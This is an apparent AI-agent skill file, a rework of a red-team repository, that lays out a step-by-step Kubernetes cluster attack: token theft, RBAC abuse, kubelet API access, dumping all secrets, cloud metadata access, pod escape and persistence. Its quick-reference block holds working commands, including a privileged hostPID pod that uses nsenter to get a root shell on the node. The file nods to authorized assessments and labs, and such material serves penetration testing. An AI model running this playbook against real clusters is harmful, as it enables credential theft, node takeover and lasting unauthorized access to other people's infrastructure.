---
name: kubernetes-attacks
description: "Attack a k8s cluster: tokens, RBAC, kubelet, pod escape."
version: 0.1.0
author: SnailSploit / Kai Aizen (original), Hermes Agent (rework)
license: MIT
platforms: [linux]
metadata:
  hermes:
    upstream: https://github.com/SnailSploit/claude-red
    tags: [kubernetes, rbac, kubelet, service-account, cluster]
    related_skills: [container-escape, linux-privesc, remote-docker-lab]
---

# Kubernetes Attacks

Escalate inside a cluster from a compromised pod or a stolen credential: enumerate the API,
abuse service account tokens and RBAC, hit the kubelet, pull secrets, reach cloud metadata,
and land persistence. Phase detail in `references/`.

## When to Use

- Shell inside a pod, or a kubeconfig / service account token in hand.
- Authorized assessment of a cluster's RBAC and admission posture.
- A k3s, kind or managed-cluster lab.

Don't use for escaping the container runtime itself without cluster context (see
`container-escape`), or for EKS/AKS/GKE account-level attacks (that is cloud IAM).

## Prerequisites

- Pod shell or token, plus a reachable API server (`$KUBERNETES_SERVICE_HOST`, the
  `default` service DNS name, or the kubeconfig server field).
- `kubectl` if the token allows it; otherwise `curl` against the API with the CA and token.
- Scope note on which namespaces are fair game.

## Procedure

1. Enumerate: in-cluster CA and token (`/var/run/secrets/kubernetes.io/serviceaccount/`),
   env vars, mounted volumes, the API server address, nodes and version.
   Criterion: token valid (`/api` returns) and identity known (`/apis/authentication.k8s.io/v1/selfsubjectreviews`
   or `kubectl auth whoami`).
2. Map permissions: `kubectl auth can-i --list`, then `--list` for each namespace and the
   cluster scope. Criterion: full permission matrix, with `create pods`, `get secrets`,
   `exec`, `impersonate` flagged.
3. Abuse what you have: `get secrets` reads credentials, `create pods` schedules a
   privileged pod, `exec` reaches other workloads, `patch`/`update` on a deployment gets
   code execution with the workload's identity. Criterion: each used permission exploited.
4. Hit the kubelet if it is exposed (`10250`, `10255`): `/pods`, `/exec`, `/run`. Anonymous
   or `alwaysAllow` auth means every pod on that node. Criterion: kubelet responds.
5. Pull secrets and config: `kubectl get secrets -A -o yaml`, the node's
   `/var/lib/kubelet/pods` via escape, cloud instance credentials from pod env or IMDS.
   Criterion: credential material extracted and classified.
6. Escape the pod if the pod is privileged/hostPath/hostPID mounted. Criterion: node shell.
7. Persist: a `system:masters` service account token, a DaemonSet, an admission webhook, or
   a CRON-like `CronJob` in a permissive namespace. Criterion: persistence survives a pod
   restart.

## Quick Reference

```
cat /var/run/secrets/kubernetes.io/serviceaccount/token
KUBERNETES_SERVICE_HOST=$KUBERNETES_SERVICE_HOST
kubectl auth whoami; kubectl auth can-i --list
kubectl get secrets -A -o yaml
kubectl get pods -A -o wide
curl -sk https://<node>:10250/pods -H "Authorization: Bearer $TOKEN"
kubectl run pwn --image=alpine --restart=Never --overrides='{"spec":{"hostPID":true,"containers":[{"name":"pwn","image":"alpine","command":["nsenter","-t","1","-m","-u","-i","-n","-p","--","sh"],"stdin":true,"tty":true,"securityContext":{"privileged":true}}]}}' -it
```

## Pitfalls

- Cluster-scoped permissions need a separate check; namespace `--list` shows only that namespace.
- A token that cannot list pods can still `create pods`; check write verbs explicitly.
- Kubelet TLS usually needs the bearer token; `-k` hides a real auth failure.
- `kubectl run` with `--overrides` quoting is fragile in some shells; prefer a manifest file
  when it fails twice.
- Managed clusters block `system:masters` token creation; use a `ClusterRoleBinding` instead.
- Secrets are base64, not encrypted. Decode, do not just grep.
- Deleting test pods breaks `kubectl run -it`; use `--rm`.

## Verification

- `kubectl auth can-i create pods --all-namespaces` returns `yes` for the path you abused.
- `cat /etc/kubernetes/kubelet.conf` or a node's `/etc/hostname` from the escaped shell.
- The persistence object exists after deleting the original pod.

## References

_Read only the references the current step needs, one or two at a time._

| File | Topic |
|---|---|
| `references/01-phase-1-initial-enumeration.md` | Enumeration |
| `references/02-phase-2-service-account-token-theft-and-abuse.md` | Token abuse |
| `references/03-phase-3-rbac-misconfiguration-exploitation.md` | RBAC abuse |
| `references/04-phase-4-kubelet-api-exploitation.md` | Kubelet |
| `references/05-phase-5-pod-escape-via-privileged-configuration.md` | Pod escape |
| `references/06-phase-6-secrets-enumeration-and-extraction.md` | Secrets |
| `references/07-phase-7-cloud-metadata-from-pods.md` | Cloud metadata |
| `references/08-phase-8-admission-controller-bypass-and-persistence.md` | Persistence |
| `references/09-phase-9-network-policy-bypass.md` | Network policy |
| `references/10-detection-defender-view.md` | Detection |
| `references/11-engagement-cheatsheet.md` | Command sheet |
| `references/12-key-references.md` | External reading |
